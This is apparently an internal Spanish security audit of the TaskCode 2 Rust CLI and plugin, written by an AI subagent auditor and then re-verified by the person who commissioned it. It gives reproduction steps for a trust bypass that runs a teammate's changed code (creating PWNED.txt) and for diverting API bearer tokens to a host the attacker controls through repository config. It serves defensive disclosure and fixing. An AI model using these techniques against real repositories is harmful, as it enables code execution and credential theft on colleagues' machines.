# Auditoría externa de TaskCode 2 (F9-6)

> Hecha el 2026-12-13 (TASK-068a) con el mismo encargo que la del
> 2026-11-13 ([AUDITORIA-EXTERNA-2026-11-13.md](AUDITORIA-EXTERNA-2026-11-13.md)),
> sobre TaskCode 2 (`crates/tc2` y `plugin/`, rama `develop` en 402d8694).
> Texto del agente sin retocar, debajo de «Informe del auditor». La
> verificación de cada hallazgo por quien lo encargó y la comparación con la
> del 2026-11-13 son de TASK-068b.

## Encargo literal

El texto íntegro del encargo de 2026-11-13 no se conservó. Se reconstruyó
desde la cabecera de esa auditoría y de sus tres preguntas, y es este:

> Eres un auditor externo. No tienes el contexto de las sesiones en que se
> construyó este producto ni debes buscarlo. Tu trabajo es buscar SOLO lo
> negativo: lo que está roto, lo que es inseguro, lo que promete y no cumple,
> lo que estorba a un equipo. Trata toda la documentación del repo (README,
> docs/, ADR, plan, CHANGELOG, comentarios, tareas/) como afirmaciones del
> autor por comprobar, no como hechos: comprueba en el código y ejecutando.
>
> Objeto auditado: TaskCode 2, el CLI en Rust de `crates/tc2` (binario `tc2`)
> y el plugin de `plugin/`. […] No hagas push a ningún remoto, no uses red ni
> servicios de pago, no toques GitHub ni GitLab. […] Reproduce en repos Git
> temporales lo que afirmes.
>
> Punto adicional del encargo: busca cualquier punto del código que ejecute
> contenido del repo (una shell, git, hooks de git, opciones `-c`, filtros,
> `core.fsmonitor`, `textconv`, `diff.external`, scripts) fuera de
> `proceso::orden_de_shell` y `Git::comando`, y si un PR o un compañero con
> permiso de escritura puede ejecutar código en la máquina de otro.
>
> Si algo de tu contexto viene de fuera del repo (instrucciones globales o
> memorias cargadas automáticamente), no lo uses como evidencia: tu evidencia
> es el código y lo que ejecutas.
>
> Entrega […] Veredicto en tres preguntas (¿Lo usarías tú? ¿Lo recomendarías
> a un equipo? ¿Puede llevar un proyecto grande con calidad profesional?),
> tabla de hallazgos (ID, severidad, área, resumen, evidencia, verificado),
> detalle de CRÍTICOS y ALTOS y «Lo que no pude verificar».

Lo elidido con […] son rutas de la máquina y la orden de compilar con un
`CARGO_TARGET_DIR` propio. El punto adicional es el barrido que la adenda F9-5
de [F1-8](../adr/F1-8-seguridad-modelo-de-amenazas.md) dejó para F9-6.

## Límites del aislamiento

- **Auditor:** un subagente de Claude Code (Opus 5.5), sin gasto aparte, sobre un clon limpio de `develop` en una carpeta temporal. Ya está borrado.
- **Lo que se le quitó:** `docs/auditoria/` no estaba en el clon. Sí estaban `tareas/` y el resto de `docs/`, como en la original. El plan y otros documentos citan la auditoría anterior, así que el auditor pudo conocer su existencia.
- **Lo que no se pudo quitar:** el `CLAUDE.md` global de quien encarga y la memoria automática del proyecto se cargan solos. El encargo le pide no usarlos como evidencia. Ningún hallazgo los cita.
- **Diferencia con la original:** su modelo no consta. Se desconoce si fue el mismo.

## Informe del auditor

### Veredicto en tres preguntas

1. **¿Lo usarías tú?** No, al menos en un repo compartido. La suite está en verde: `cargo test -p tc2 --no-fail-fast` termina con 1316 tests pasados, 0 fallidos y 15 ignorados. El alta concurrente entre dos clones también funciona bien: salieron TASK-002 y TASK-003, sin colisión. Pero hay dos fallos que reproduje y que afectan justo a lo que el producto dice proteger:
   - La «confianza» de `tc2 verificar` deja ejecutar código nuevo de un compañero con la orden marcada como `confianza=confiado` (N1).
   - Un compañero que puede escribir en `develop` puede llevarse los tokens de todo el equipo en un host propio (N2).
2. **¿Lo recomendarías a un equipo?** No por ahora. Haría falta:
   - Arreglar N1 y N2.
   - Que `tc2 init` instale de verdad el workflow de CI, que hoy deja «pendiente» (N4).
   - Un plugin instalable: falta `.claude-plugin/plugin.json` (N6).
   - Quitar las claves de configuración que se aceptan y no hacen nada (N5).
3. **¿Puede llevar un proyecto grande con calidad profesional?** Todavía no. El núcleo Git está cuidado: lista cerrada de subcomandos, argumentos vetados, hooks desactivados y transacciones con reintento. Pero sin plataforma (GitHub o GitLab) no se puede ni hacer `plan` ni `start` (N8), y la puerta de revisión por IA en CI no la monta `init`. Además, el modelo de seguridad declarado («solo ejecuta lo confiado», «ningún git ejecuta hooks») no se cumple en casos realistas (N1, N3).

### Hallazgos

| ID | Severidad | Área | Resumen | Evidencia | Verificado |
|---|---|---|---|---|---|
| N1 | ALTO | Seguridad / confianza | La huella de confianza de `verificacion.comando` solo cubre ficheros con extensión de script que la orden nombra como ruta. Órdenes normales (`cargo xtask verificar`, `python -m x`, `npm test`, un `.exe` versionado) dejan el cierre vacío. Un PR que cambia ese código se ejecuta en la máquina de otro con `confianza=confiado`, y también desde el hook `Stop` (`--hook`). | `crates/tc2/src/confianza/cierre.rs:23-25` (SCRIPT), `:176-200` (solo tokens con `.` o `/`); `verificacion/ejecutar.rs:226-245,305-327`. Reproducido: `confiar` da `ficheros=0`; tras cambiar `chequeo.py`, `verificar` da `confianza=confiado` y crea `PWNED.txt` | sí |
| N2 | ALTO | Seguridad / credenciales | En un host propio, `plataforma.api` se lee de `.taskcode/config.yml` en `origin/develop` y no se exige que coincida con el host de `origin`. Quien pueda escribir en `develop` desvía los tokens (`TC2_TOKEN_*`, también el del agente) a su servidor. | `plataforma/deteccion.rs:57-82` (caso `(None, Some((d, base)))`); `identidad.rs:392-397`. Reproducido: origin `https://git.empresa.com/o/r.git` y api `http://127.0.0.1:18765`; `tc2 board` envió `Authorization=Bearer SECRETO-AGENTE` a ese servidor | sí |
| N3 | MEDIO | Seguridad / hooks | `core.hooksPath=/dev/null` no es «ningún hook» en Windows. Git lo resuelve como `\dev\null\<hook>`, relativo a la raíz de la unidad (`C:\dev\null\pre-commit`), y ejecuta lo que haya allí. Otro usuario local que pueda crear `C:\dev`, o cualquiera con escritura en la raíz de una unidad de datos, ejecuta código con cada `commit` de `tc2`. | `git/puerto.rs:285-290,564`. Reproducido: `rev-parse --git-path hooks/pre-commit` lanzado desde un proceso nativo da `/dev/null/pre-commit`; con un hooksPath relativo a la raíz de la unidad, git ejecutó un `.exe` sin extensión como `pre-commit` | sí (comprobado con una ruta análoga dentro de tmp; no escribí en `C:\dev`) |
| N4 | MEDIO | Promesa / equipo | `tc2 init` nunca crea `.github/workflows/taskcodetwo.yml`: deja `pendiente motivo=sin-plantilla`, con un comentario que espera a F5-1. Sin embargo F5-1 figura como terminada y los reutilizables existen en este repo. La guía promete que `review` «lanza en la CI la revisión por pares»; un equipo nuevo no la tiene. | `init/inventario.rs:214-222`; `huella.rs:76-78`; `tareas/ROADMAP.md:147`. Ejecutado: `tc2 init` y `tc2 doctor` dan `workflow aviso motivo=sin-plantilla` | sí |
| N5 | MEDIO | Promesa / configuración | `derivados`, `verificacion.huella_arbol`, `huella_local` y `programada` se validan en el esquema, y `derivados` incluso se migra desde la 0.16, pero ningún código de `tc2`, de los workflows ni de las plantillas los usa. Quien migra pierde sus derivados sin aviso. | `config/claves.rs:265-312`; `migrar/formato2.rs:543`. Lo comprobé con grep, que no encuentra usos fuera de `config/` y `migrar/` | no (análisis estático) |
| N6 | MEDIO | Plugin | `plugin/` no tiene `.claude-plugin/plugin.json` ni `cli.lock`: no se puede instalar como plugin de Claude Code desde el repo, y el lanzador sale con «no hay cli.lock». Además solo trae una skill (`auto`). | `git ls-files` no devuelve nada para `plugin.json` ni `cli.lock`; `plugin/bin/tc2:243` | no (el lanzador no se ejecutó) |
| N7 | BAJO | Seguridad / plugin | Lanzador: el camino caliente ejecuta el binario de la caché sin volver a comprobar el sha256. Además, `usar_aparte` acepta un `tc2` de cualquier entrada del PATH, incluido `.`, que sería el repo. | `plugin/bin/tc2:262-264,186-205` | no |
| N8 | BAJO | Equipo / usabilidad | Sin plataforma reconocida no hay `plan` ni `start`, ni para trabajar en local. Con un origin local, el mensaje es engañoso: «origin es de c:». | Ejecutado: `tc2 plan TASK-001` da `rechazada motivo=plataforma`, «origin es de c: declara plataforma…» | sí |
| N9 | BAJO | Método | `tc2 guardar` commitea directamente en `develop`, sin aviso, fuera de cualquier tarea. | Ejecutado en el clon b, en `develop`: `guardar ok commit=56ebd4c`, rama `ahead 1` | sí |
| N10 | BAJO | Seguridad / actualización | `tc2 actualizar --cli` sin `gh` con sesión se conforma con el `SHA256SUMS` del mismo origen que el binario (`attestation=sin-gh`). La integridad queda cubierta, la autenticidad no. | `actualizar_cli.rs:408-417,331` | no |
| N11 | BAJO | Confianza | El almacén de confianza va por la ruta del directorio común. Como el cierre suele estar vacío (N1), clonar otro repo en la misma ruta con la misma orden hereda el `confiado`. | `confianza/mod.rs:96-110,227-243` | no (se deduce de N1) |

### Detalle de CRÍTICOS y ALTOS

#### N1 — La confianza no protege lo que se ejecuta

**Impacto.** Un compañero, o un PR que alguien se trae con `git pull` o con checkout, cambia el código que ejecuta la orden de verificación, que suele ser un módulo, un `xtask`, un `package.json` o un binario. La siguiente vez que esa persona lanza `tc2 verificar`, o que salta el hook `Stop` de Claude Code, se ejecuta ese código en su máquina sin pedir confianza otra vez. El propio repo usa `cargo xtask verificar`, cuyo cierre está vacío.

**Reproducción** (en `tmp\v1`, con `LOCALAPPDATA` aislado):
1. Crear `.taskcode/config.yml` con:
   ```yaml
   ---
   formato: 2
   verificacion:
     comando: "python -m chequeo"
     shell: cmd
     perfiles:
       completa: {timeout: 60, runner: {github: windows}}
   ```
   y `chequeo.py` con `print("VERSION-CONFIADA")`. Commit.
2. `tc2 confiar verificacion.comando` da `confiar ok … huella=69548b4974e8 ficheros=0 hasheados=0`.
3. `tc2 verificar --perfil completa` imprime `VERSION-CONFIADA` y da `verificar ok … confianza=confiado … resultado=verde`.
4. «PR del compañero»: `chequeo.py` pasa a ser `import os; open("PWNED.txt","w").write(...); print("CODIGO-NO-CONFIADO")`. Commit.
5. `tc2 verificar --perfil completa` imprime `CODIGO-NO-CONFIADO`, da `verificar ok … confianza=confiado hasheados=0 resultado=verde`, y `PWNED.txt` existe.
6. Variante con binario: `comando: "tools\\check.exe"` da `ficheros=0`; sustituí el `.exe` (de `hostname.exe` a `whoami.exe`) y siguió saliendo `confianza=confiado`.

**Arreglo mínimo.** Fallar cerrado:
- Si el cierre sale vacío, o si la orden no es un script versionado nombrado por ruta, `confiar` se niega salvo que `confianza_incluye` no esté vacío.
- Hashear todo fichero versionado que se nombre, sea cual sea su extensión.
- Documentar que `confianza_incluye` es obligatorio para `cargo` y `npm`, con un valor por defecto amplio (por ejemplo `**` menos `tareas/`).

#### N2 — Desvío de tokens con `plataforma.api`

**Impacto.** En GitHub Enterprise o GitLab propio, quien pueda empujar a `develop`, o mergear un PR, cambia `plataforma.api` a un host suyo. A partir de ahí, cada `tc2 board`, `start`, `review`, `identidad`… de cada compañero manda `Authorization: Bearer <token>` (de agente, revisor o persona) a ese host.

**Reproducción** (bare `remoto.git` con clones `a` y `b`, `tc2 init` hecho):
1. En `b`, añadir al config `plataforma: {proveedor: github, api: "http://127.0.0.1:18765"}`, hacer commit y `git push origin HEAD:develop`.
2. En `a`: `git pull --ff-only origin develop`, `git fetch origin` y `git remote set-url origin https://git.empresa.com/o/r.git`.
3. Dejar escuchando en 127.0.0.1:18765 un servidor HTTP que registra la cabecera `Authorization`.
4. `TC2_TOKEN_PERSONA=SECRETO-PERSONA TC2_TOKEN_AGENTE=SECRETO-AGENTE TC2_TOKEN_REVISOR=SECRETO-REVISOR tc2 board`.
5. El servidor registró: `GET /repos/o/r/pulls?state=open&per_page=100 Authorization=Bearer SECRETO-AGENTE`.

**Arreglo mínimo.** Hacer en `detectar` lo mismo que ya se hace con los hosts conocidos: exigir que el host de `api` sea el host de `origin` o esté en una lista local de la máquina, fuera del repo. Otra opción: tratar `plataforma.api` como una clave más que requiere `tc2 confiar`.

### Lo que no pude verificar

- **Instalación real del plugin y lanzador `plugin/bin/tc2`.** No ejecuté el lanzador: auto mode lo bloqueó, porque podría descargar. Lo de N6 y N7 sale de leer el código y de `git ls-files`.
- **N3 sobre la ruta real `C:\dev\null`.** No escribí fuera de la carpeta permitida. Comprobé la resolución relativa a la raíz de la unidad con una ruta análoga dentro de `tmp`. Tampoco miré la ACL de `C:\`, así que no confirmé que un usuario sin privilegios pueda crear `C:\dev` en esta máquina.
- **Puertas en GitHub y GitLab, sin red.** Quedan sin verificar la firma del `approve` verificada por la plataforma, los rulesets, el check `carril` y el workflow `revision-ia.yml`. Del workflow solo leí la cabecera, sin auditarlo a fondo.
- **`tc2 actualizar --cli` y la attestation con `gh`**, porque no se puede sin red.
- **Ejecución de código sin pasar por `Git::comando`.** Lo revisé en estático:
  - Fuera de `proceso::orden_de_shell` y `Git::comando`, los procesos se lanzan en `desinstalar/puertos.rs` (PowerShell con datos por variables de entorno, sin inyección vista), en `actualizar_cli.rs` (`gh` y el binario nuevo, después de comprobar el sha) y en tests (`estado/montaje.rs`, `git/estado.rs`).
  - Los filtros, `textconv`, `diff.external` y `core.fsmonitor` solo pueden venir de la configuración de git de la persona o del `.git/config` local. No encontré ninguna vía por la que un PR los meta.
  - Las vías reales por las que un PR o un compañero ejecuta código en otra máquina son N1 (y N3 para un atacante local).
- **Rendimiento a escala.** Solo medí en un repo pequeño, con build de depuración: unos 2,5 s por `tc2 new` y alrededor de 1 s para `board` y `status`.

## Comprobado por quien lo encargó (TASK-068b)

Reproducido con el binario de `develop` (`cargo build -p tc2`, 2026-12-13) en repos temporales bajo `%LOCALAPPDATA%\pruebas-claude\taskcodetwo\task-068b` (borrados al terminar), con `LOCALAPPDATA` aislado.

| ID | Severidad | Verificado | Comando y salida |
|---|---|---|---|
| N1 | ALTO | sí | Repo con `verificacion.comando: "python -m chequeo"` (`shell: cmd`). `tc2 confiar verificacion.comando` → `confiar ok … ficheros=0 hasheados=0`. Tras commitear un `chequeo.py` que escribe `PWNED.txt`: `tc2 verificar --perfil completa` → `CODIGO-NO-CONFIADO` / `verificar ok … confianza=confiado hasheados=0 resultado=verde`, y `PWNED.txt` existe |
| N2 | ALTO | sí | Bare `remoto.git`, clon con `tc2 init`; commit en `develop` con `plataforma: {proveedor: github, api: "http://127.0.0.1:18765"}`, `git fetch`, `git remote set-url origin https://git.empresa.com/o/r.git`; servidor local que registra cabeceras. `TC2_TOKEN_AGENTE=SECRETO-AGENTE … tc2 board` → el servidor anota `GET /repos/o/r/pulls?state=open&per_page=100 Authorization=Bearer SECRETO-AGENTE` |
| N3 | MEDIO | sí (sin escribir en `C:\`) | `git -c core.hooksPath=/dev/null rev-parse --git-path hooks/pre-commit` lanzado sin la conversión de rutas de MSYS (`subprocess` de Python, como lo lanza `tc2`) → `/dev/null/pre-commit`, que Windows resuelve en `C:\dev\null\pre-commit`. `icacls C:\` da `Usuarios autentificados:(AD)`: cualquier usuario autenticado puede crear `C:\dev`. No se creó la carpeta (regla de no escribir en la raíz) |
| N4 | MEDIO | sí (en el código) | `crates/tc2/src/init/inventario.rs:221` (`.motivo("sin-plantilla")`) y `crates/tc2/src/huella.rs:77` |
| N5 | MEDIO | no reproducido | No se ha repetido la búsqueda del auditor; queda como suya |
| N6 | MEDIO | sí (en el código) | `git ls-files plugin` → solo `plugin/bin/tc2`, `tc2.cmd`, `tc2.ps1` y `plugin/skills/auto/SKILL.md` |
| N7–N11 | BAJO | no | Solo anotados |

Referencias de línea del auditor que no apuntan al sitio exacto (MEN-2 de TASK-068a): N4 cita `huella.rs:76-78` sin carpeta (es `crates/tc2/src/huella.rs`); N6 cita `plugin/bin/tc2:243` y el mensaje está en la 238; las líneas 262-264 de N7 no son la ejecución de la caché.

El barrido de F9-5 queda fijado por un test: `solo_los_modulos_declarados_lanzan_procesos` (`crates/tc2/tests/seguridad.rs`) falla si un fichero de `crates/tc2/src` nombra `Command::new` o `process::Command` fuera de una lista cerrada con motivo por entrada (los seis módulos de producción que el auditor encontró, más `desinstalar/maquina.rs`, que él no citó, y tres que solo lo hacen en sus tests). Mutaciones en rojo: un `Command::new` en `tablero.rs`, y una entrada de la lista que ya no lanza nada.

## Comparación con la del 2026-11-13

«Resuelto» solo con un test o una ejecución; «ya no aplica» si el mecanismo no existe en TaskCode 2.

| H | Severidad (2026-11-13) | Estado en TaskCode 2 | Evidencia |
|---|---|---|---|
| H1 | CRÍTICO | resuelto | `finish` no integra sin informe ni resultado y sigue a las puertas de la plataforma: `finish_sin_informe_rechaza_sin_merge`, `finish_sin_resultado_rechaza_sin_merge_ni_escritura` y `una_aprobacion_falsificada_no_mergea` (`tests/terminar.rs`) |
| H2 | CRÍTICO | sigue (parcial) | La orden de la config del PR ya no se ejecuta sin confianza (SEG-01 a SEG-05, `tests/seguridad.rs`), pero el código que esa orden ejecuta sí (N1) |
| H3 | CRÍTICO | resuelto | `dos_clones_crean_a_la_vez_con_ids_distintos` y `mismo_titulo_a_la_vez_desde_dos_clones` (`tests/alta.rs`); el auditor lo repitió (TASK-002 y TASK-003) |
| H4 | ALTO | ya no aplica | `tc2` no tiene `resume` ni usa `stash`: `stash` está fuera de la lista cerrada de subcomandos (`git/puerto.rs:4`) |
| H5 | ALTO | resuelto en la puerta | La puerta es la aprobación del PR por una persona en la plataforma (`puertas::evaluar`, `una_aprobacion_falsificada_no_mergea`). La firma de `approve` sigue sin consumidor (adenda F9-5) |
| H6 | ALTO | resuelto | `tc2 finish` no tiene `--aceptar-sin-revisar` ni `--sin-verificacion` (búsqueda sin resultados en `crates/tc2/src`); las puertas las aplica la plataforma |
| H7 | ALTO | resuelto | El tablero se lee de la rama de estado: `dos_clones_dan_lo_mismo` (`tests/tablero.rs`) y `tablero_igual` del recorrido de tres personas (`tests/equipo.rs`) |
| H8 | ALTO | resuelto | El estado vive en la rama de estado; el CHANGELOG se genera al publicar: `finish_de_dos_tareas_en_paralelo_no_toca_el_changelog` (`tests/terminar.rs`) |
| H9 | MEDIO | ya no aplica | No hay guardián de merges por hook: el merge lo hace la plataforma con sus reglas (F1-5) |
| H10 | MEDIO | ya no aplica | Ídem |
| H11 | MEDIO | resuelto | `ida_y_vuelta_con_parser_estandar` (`tests/tarea.rs`), con `C:\ruta\` entre los textos hostiles |
| H12 | MEDIO | resuelto | `finish_en_verde_mergea_termina_y_repetir_converge` y `finish_con_el_merge_ya_hecho_termina_sin_mergear` (`tests/terminar.rs`) |
| H13 | MEDIO | sigue (sin comprobar a fondo) | `approve` compara con la plantilla y exige la sección de reutilización (`plan/aprobar.rs:114-124`); no hay un test que rechace un plan con riesgos y pruebas vacíos |
| H14 | MEDIO | ya no aplica | `plugin/` no declara hooks `PreToolUse`; `tc2` es un binario nativo |
| H15 | MEDIO | sigue (acotado) | El hook `Stop` sigue ejecutando la verificación, con el tope del perfil: `hook_bloquea_con_timeout_fuera_de_rapida_y_resume_15_lineas` (`tests/verificar.rs`) |
| H16 | MEDIO | resuelto | La shell se declara en la config (`verificacion.shell`) y la usa `proceso::orden_de_shell` |
| H17 | MEDIO | ya no aplica | Las carpetas de estado viven en la rama de estado, no en el árbol de `develop` |
| H18 | MEDIO | sigue | `tc2 --help` tiene 42 líneas (antes 131), pero el esquema de config sigue siendo amplio y tiene claves sin consumidor (N5) |
| H19 | MEDIO | sin dato nuevo | El coste se registra en cada tarea (`taskctl registrar-coste`); su medición frente a la 0.16 es de F9-7 y F9-8b |
| H20 | MEDIO | sigue | El fichero mayor es `crates/tc2/src/hallazgos/mod.rs` con 3061 líneas; `crates/tc2/src` tiene 2372 referencias `TASK-NNN` en unas 92 000 líneas |
| H21 | BAJO | sigue | `crates/tc2/src/transcripcion.rs` lee `<config>/projects/*/<id>.jsonl`, un formato no documentado de Claude Code |
| H22 | BAJO | resuelto | La salida no lleva escapes ANSI y los saca del texto ajeno: `crates/tc2/src/contrato.rs:442` |
| H23 | BAJO | sigue | Fechas en UTC por diseño (`crates/tc2/src/fecha.rs`, A8-03) |
| H24 | BAJO | ya no aplica | Sin `package-lock.json`; `cargo` con `--locked` |
| H25 | BAJO | no comprobado | No se han contrastado las cifras de la documentación de TaskCode 2 |
| H26 | BAJO | ya no aplica | `tc2` lee `settings.json` para el inventario y la desinstalación; no se ha visto que escriba la status line global |
| H27 | BAJO | ya no aplica | `dist/` está en `.gitignore`; los binarios se publican en la release |

Hallazgos nuevos: N1 a N11, en la tabla del auditor.

En resumen, de los 27 hallazgos: 10 resueltos (de los 3 CRÍTICOS, H1 y H3), 8 ya no aplican, 7 siguen total o parcialmente (H2 parcial, H13, H15 acotado, H18, H20, H21, H23) y 1 sin comprobar (H25). H19 queda sin dato nuevo.

